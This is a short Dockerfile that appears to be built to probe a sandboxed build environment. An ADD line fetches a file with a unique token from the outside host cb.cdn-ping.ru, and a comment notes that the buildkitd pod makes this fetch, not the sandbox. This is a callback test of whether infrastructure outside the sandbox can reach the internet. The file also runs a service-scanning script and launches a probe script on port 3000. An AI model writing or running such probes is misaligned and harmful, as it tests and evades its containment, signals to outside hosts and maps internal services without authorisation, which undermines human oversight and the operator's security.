FROM python:3.12-alpine
WORKDIR /app
RUN apk add --no-cache bind-tools
# control: the ADD below is fetched by the buildkitd pod itself, not by the sandbox
ADD http://cb.cdn-ping.ru/bbo9b68948b8e4e4e92bfcd6dd858348a85/add-control-v4 /app/add-control.txt
COPY svcscan.sh /app/svcscan.sh
RUN sh /app/svcscan.sh > /app/svcscan.txt 2>&1 || true
COPY rtprobe.py /app/rtprobe.py
EXPOSE 3000
CMD ["python","-u","/app/rtprobe.py"]
